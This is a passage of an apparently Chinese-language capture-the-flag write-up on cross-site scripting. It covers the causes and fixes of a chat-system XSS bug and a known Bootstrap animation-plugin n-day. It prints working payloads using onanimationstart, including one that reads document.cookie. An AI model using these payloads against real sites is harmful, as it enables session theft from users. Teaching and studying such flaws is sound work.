![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODVhNjNhMWRiNzdhMTE1MmIwOTVlM2YzYjcxZDgxMmRfaUthU0Y5THV6NnhZekdVMzVqU2NScGs2TnlJS1ZJd3BfVG9rZW46T3dOOGJ6ZVcwb3lIR1B4dnB4QmNySDZSbldkXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NmFiODUyZTJjNTI5ZjAxNjA4MTBkYTQ2OTA5Zjc0Y2VfYmdXTjN4QmViS0hBdHRldnEzQ3MwamJldG9XU09TT2VfVG9rZW46T0JCQmJZakFsb3FQNEZ4SmpxR2NLRlVmbmxFXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞原因

聊天系统未对用户输入的内容做**XSS 过滤 / 转义**，允许插入`<a>`标签和`javascript`伪协议；

人工客服界面直接渲染用户输入的链接，且未限制链接的协议类型

## 修复建议

对聊天输入内容做**HTML 实体转义**，禁止插入`<a>`等标签；

限制链接的协议类型，仅允许`http/https`等合法协议，禁止`javascript`伪协议；

为敏感 Cookie 设置`HttpOnly`属性，防止前端 JS 读取

# Bootstrap Realsite XSS

## 进入目标页面

进入目标页面，能看见bootstrap框架搭建的用户提交功能的界面

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTZiM2RmMTgwNjk4ODc3ZDQ5ODYwYjAxMDkwYjgxY2ZfblV5TE5vNXJVRGV4OEg0dVZjdGxSN1lTdnV0cFJibkpfVG9rZW46VEFvM2JLdkU0b0xGZWx4bGdhOGM4U0VqbklmXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

属于框架自身的 nday 漏洞 Bootstrap的插件有xss漏洞

## 测试

通过搜索发现 这个版本的Bootstrap有 progress-bar-animated onanimationstart 这个动画插件的漏洞

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZjU3Njk0ZjM2NjhlMjkwZjdhNjIxNjRiOWU5MDdlNGVfOWVQYXRiNFNaM1BqTGw2R2RaSlQ3MVRWanRxcGZxYnlfVG9rZW46UEE1ZWJKYnBDbzNta214MDNIS2N0ZGxIblJlXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

```javascript
<xss class=progress-bar-animated onanimationstart=alert(1)>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2JjNTJhODBhZDY5NzVmNjI5ZTVkMzllOTg3NjU4OTVfQm1RR0UwMXhaemRla0NtWUlEMGpWZmRPdU5CbW1NTHBfVG9rZW46RTN4QmI0RHpnbzhabGF4TmQ2YmM5SkI0bm5iXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 构造payload

构造可以获取flag的payload

```javascript
<xss class=progress-bar-animated onanimationstart=alert(document.cookie)>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjQ5NmE3NDQ4ZGU3NzViZmNkMmNhMWE5OTc4MjA3Y2FfcTU3RnlscVZpYnR4bklaeTZWRE5hSWRiNmtwc0kzaGRfVG9rZW46QmpFSWJSY0Mzb0p4M214SEtWdWNIMHhxbklkXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞原因

使用的框架存在 nday 漏洞

## 修复建议

更新框架版本
